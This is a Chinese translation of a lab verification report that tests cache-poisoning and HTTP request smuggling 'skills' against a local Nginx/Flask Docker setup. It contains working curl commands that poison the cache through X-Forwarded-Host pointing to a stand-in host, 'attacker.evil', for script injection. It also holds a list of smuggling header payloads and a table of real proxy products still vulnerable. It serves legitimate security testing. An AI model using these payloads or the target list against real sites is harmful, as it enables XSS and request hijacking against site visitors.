> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/verification/phase2h-smuggling-cachepoison.md](../../verification/phase2h-smuggling-cachepoison.md)

# 验证：Phase 2H，缓存投毒 + HTTP 走私

> 通过 Docker 搭建的双服务器实验环境（Nginx 1.27 代理 + gunicorn/Flask 源站）。缓存投毒成功；HTTP 走私**未成功**，而这种失败模式正是一种能更新技能内容的坦诚阴性结果。

## 目标

`docker-compose.yml` 构建 Nginx 1.27（前端启用 `proxy_cache`）+ 由 gunicorn 提供服务的 Flask（源站反射 `X-Forwarded-Host`）。

存放于 `docs/verification/phase2h-lab/`。

```bash
mkdir -p ~/phase2h-lab && cd ~/phase2h-lab
# Copy the docker-compose.yml + origin/ + nginx/ from docs/verification/phase2h-lab/
docker-compose up -d --build
# Front-end on :58016, origin on :58015
```

| 端点                      | 缺陷                                                                  | 技能                  |
| ------------------------- | --------------------------------------------------------------------- | --------------------- |
| `GET /`（由 Nginx 缓存）  | `X-Forwarded-Host` 被反射进 `<link>`/`<script>` URL；缓存键忽略请求头 | `hunt-cache-poison`   |
| 原始 TCP 连接至 Nginx :80 | CL.TE / TE.CL / 混淆变体                                              | `hunt-http-smuggling` |

---

## 测试 19：通过 X-Forwarded-Host 的缓存投毒（`hunt-cache-poison`）

**初始提示词：**

> “Nginx 位于这个应用前端，页面通过 `<script src=https://...>` 标签加载 JS，其中包含 X-Forwarded-Host 请求头的值。我能投毒缓存吗？”

**自动触发的技能：** `hunt-cache-poison`，描述包含“未键入输入（unkeyed inputs：X-Forwarded-Host、X-Original-URL、自定义请求头）”。

**来自 `hunt-cache-poison` 的技术：**

> `X-Forwarded-Host: attacker.com`（污染 script src URL）→ 响应被缓存 → 后续所有访问者都会收到被投毒的页面。

### 实际攻击

```bash
# 1. Attacker hits a fresh URL with X-Forwarded-Host pointing to attacker domain.
#    Use a cache-buster query so we're not served an existing cache entry.
URL="http://localhost:58016/?cb=$(date +%s%N)"

curl -i -H "X-Forwarded-Host: attacker.evil" "$URL"
```

攻击者得到的响应：

```
X-Cache-Status: MISS
...
  <link rel="stylesheet" href="https://attacker.evil/static/style.css">
  <h1>Welcome — assets load from attacker.evil</h1>
```

源站将 `attacker.evil` 反射进了响应。Nginx 仅以 `$scheme$request_method$host$request_uri` 为键缓存该响应，而不以 `X-Forwarded-Host` 为键。

### 受害者命中

```bash
# Victim makes a normal request (no special headers) to the same URL
curl -i "$URL"
```

受害者得到的响应：

```
X-Cache-Status: HIT
...
  <link rel="stylesheet" href="https://attacker.evil/static/style.css">
  <h1>Welcome — assets load from attacker.evil</h1>
```

**`X-Cache-Status: HIT`**：受害者从缓存中得到被投毒的响应。CSS / JS URL 现在指向 `https://attacker.evil/`。受害者的浏览器将加载攻击者控制的资源。

### 影响链

1. 攻击者（单个请求）投毒该 URL 的缓存
2. 缓存 TTL = 5 分钟（实验环境配置）→ 在 5 分钟内，每个访问该 URL 的访客都会收到被投毒的响应
3. 受害者的浏览器获取 `https://attacker.evil/static/app.js` → 攻击者控制受害者在页面上下文中执行的 JS（通过缓存投毒的 XSS）

`hunt-cache-poison` 的链条：**缓存投毒 + 反射的未键入请求头 → 对所有 CDN 缓存访客的持久化 XSS**。已验证。

### 结论

**PASS：实测缓存投毒 + XSS 利用链。** 完全采用 `hunt-cache-poison` 中的技术。`triage-validation` 的 7-Question Gate 全部 7 项通过，Critical。

---

## 测试 20：Nginx 1.27 上的 HTTP 走私（`hunt-http-smuggling`）

**初始提示词：**

> “Nginx 位于 gunicorn 前端，正在测试 CL.TE / TE.CL 走私。”

**自动触发的技能：** `hunt-http-smuggling`，描述包含“CL.TE, TE.CL, H2.CL, H2.TE”、“混淆变体（冒号前空格、尾随空格、小写、混合大小写）”。

### 技能中的探测

对 Nginx 1.27 通过原始 TCP 尝试了八种 payload 变体：

| 变体             | 请求头                                                        | 结果     |
| ---------------- | ------------------------------------------------------------- | -------- |
| 经典 TE.CL       | `Transfer-Encoding: chunked` + `Content-Length: 4`            | HTTP 400 |
| 经典 CL.TE       | `Content-Length: 13` + `Transfer-Encoding: chunked`           | HTTP 400 |
| 冒号前空格       | `Transfer-Encoding : chunked`                                 | HTTP 400 |
| 尾随空格         | `Transfer-Encoding: chunked `（尾随空格）                     | HTTP 400 |
| Tab 分隔符       | `Transfer-Encoding:\tchunked`                                 | HTTP 501 |
| 小写值           | `Transfer-Encoding: Chunked`                                  | HTTP 400 |
| 混合大小写请求头 | `TrAnSFER-eNCODing: chunked`                                  | HTTP 400 |
| 双 TE            | `Transfer-Encoding: cow` + `Transfer-Encoding: chunked`       | HTTP 400 |
| X 前缀走私       | `X-Transfer-Encoding: chunked` + `Transfer-Encoding: chunked` | HTTP 400 |

**全部 9 个 payload 均被拒绝。** Nginx 1.27 默认严格执行 **RFC 9112**。当 `Content-Length` 与 `Transfer-Encoding` 同时存在时，请求会直接在前端以 HTTP 400 终止。

Tab 分隔符变体返回 `501 Not Implemented`，Nginx 将编码名解析为 `\tchunked` 并作为未知编码拒绝，而不是视其为与 `chunked` 相同的编码。无论如何，走私均失败。

### 验证发现：现代 Nginx 已针对 HTTP 走私加固

Nginx >= 1.21（以及确证的 1.27）对 `Content-Length` 和 `Transfer-Encoding` 实现了严格的 RFC 9112 解析。`hunt-http-smuggling` 中记录的经典 CL.TE / TE.CL / 混淆变体在默认 Nginx 配置下无法复现。

**这并不否定该技能的 payload。** 已知仍受一种或多种变体影响的目标：

| 目标生态                          | CL.TE  | TE.CL  | H2.CL                  | H2.TE | 状态（2024-2026）                 |
| --------------------------------- | ------ | ------ | ---------------------- | ----- | --------------------------------- |
| HAProxy ≤ 2.4（旧配置）           | ✓      | ✓      | —                      | —     | **存在漏洞**，参见 CVE-2021-40346 |
| AWS ALB + 特定上游                | 部分   | 部分   | ✓                      | ✓     | 2022-2024 年有多份已披露付费报告  |
| Cloudflare → S3 / Lambda 组合     | —      | —      | ✓                      | ✓     | H2 降级攻击                       |
| 旧版 F5 BIG-IP（TMM < 16）        | ✓      | —      | —                      | —     | 厂商公告                          |
| Citrix ADC / NetScaler（旧固件）  | ✓      | ✓      | —                      | —     | 2020-2022 年披露                  |
| Squid 3.x                         | ✓      | —      | —                      | —     | 旧部署                            |
| Apache Traffic Server（旧版）     | ✓      | ✓      | ✓                      | ✓     | PortSwigger 研究                  |
| 自定义 Python 代理（无 RFC 强制） | ✓      | ✓      | —                      | —     | 经常存在漏洞                      |
| **Nginx 1.21+**                   | **否** | **否** | 部分（仅 HTTP/2 入口） | 部分  | 已加固                            |
| **Caddy 2.x**                     | 否     | 否     | —                      | —     | 已加固                            |
| **Envoy 1.20+**                   | 否     | 否     | 部分                   | 部分  | 多数路径已加固                    |

**操作者规则：** 在投入时间测试 CL/TE 走私前，先对前端做指纹识别：

```bash
curl -sI https://target/ | grep -i "Server:"
# If: nginx/1.21+, caddy 2.x, envoy 1.20+ → CL/TE classic is dead
# If: HAProxy, AWS ALB, Cloudflare → run the matrix
# If: server header absent or unidentifiable → assume hardened until proven otherwise
```

HTTP/2 降级攻击（H2.CL / H2.TE）在 2024-2026 年对许多 CDN+源站链仍然可行，因为 CDN 对客户端使用 HTTP/2，但对源站使用 HTTP/1.1，而降级可能引入 CL/TE 混淆。这些攻击要求前端具备支持 HTTP/2 的代理；**`hunt-http-smuggling` 应为现代目标增加 H2 降级专用的探测**。

---

## 已关闭的技能内容缺口（hunt-http-smuggling）

为 `hunt-http-smuggling` 添加目标适用性矩阵，使操作者不在已加固的 Nginx/Caddy/Envoy 上浪费时间，转而关注：

1. **针对 CDN+源站链的 H2.CL / H2.TE 攻击**（现代主流向量）
2. **旧式代理指纹**（HAProxy、Squid、F5、Citrix），经典 CL/TE 仍有效
3. 较少受审视的技术栈中的**自定义代理实现**

---

## 总结：Phase 2H

| #   | 测试                             | 技能                  | 结果                                                 |
| --- | -------------------------------- | --------------------- | ---------------------------------------------------- |
| 19  | 通过 X-Forwarded-Host 的缓存投毒 | `hunt-cache-poison`   | PASS：受害者从缓存中获得攻击者的 CSS/JS URL          |
| 20  | Nginx 1.27 上的 HTTP 走私        | `hunt-http-smuggling` | **阴性：Nginx 已加固**。缺口通过目标适用性矩阵关闭。 |

**Phase 2 合并验证目前：已演练 24+ 个技能。已编目并关闭 9+ 个技能内容缺口。**

这是两个阶段中第二次“坦诚阴性 + 内容更新”循环（Phase 2G XXE + Phase 2H 走私）。两者都产生了更新，使技能内容更贴合 2026 年的部署现实。

---

## 实验环境清理

```bash
docker-compose down
```

容器为临时性的，无需持久化。
